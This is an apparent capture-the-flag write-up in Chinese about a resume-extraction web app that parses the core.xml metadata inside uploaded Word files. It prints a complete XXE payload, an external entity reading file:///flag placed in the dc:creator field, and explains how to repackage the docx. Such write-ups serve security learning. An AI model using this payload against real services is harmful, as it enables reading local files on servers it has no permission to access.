这道题目是一个Word文档简历提取程序，可以提取Word文档压缩包里的`docProps/core.xml`文件里`<dc:creator>`标签里的内容，所以题目是会解析这个xml文件的，题目没有任何过滤，可以直接修改这个文件里的内容。把core.xml修改成
```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE root [
    <!ENTITY xxe SYSTEM "file:///flag">
]>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" xmlns:dcmitype="http://purl.org/dc/dcmitype/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><dc:title></dc:title><dc:subject></dc:subject><dc:creator>&xxe;</dc:creator><cp:keywords></cp:keywords><dc:description></dc:description><cp:lastModifiedBy>niu136830@163.com</cp:lastModifiedBy><cp:revision>2</cp:revision><dcterms:created xsi:type="dcterms:W3CDTF">2026-08-13T02:57:00Z</dcterms:created><dcterms:modified xsi:type="dcterms:W3CDTF">2026-08-13T02:57:00Z</dcterms:modified></cp:coreProperties>
```
重点是把`<dc:creator>&xxe;</dc:creator>`换成这个。引用读取的/flag文件，这样就会直接在主页显示。
这里踩了一个坑，就是修改完文件准备再压缩打包成docx时出现问题。如果你直接对着文件夹直接压缩，生成的压缩包里面又嵌套了一层文件夹，这样是不符合docx格式的，所以压缩的时候需要用鼠标选中文件夹里的全部内容然后右键压缩
![](photo/Pasted%20image%2020260813112831.png)



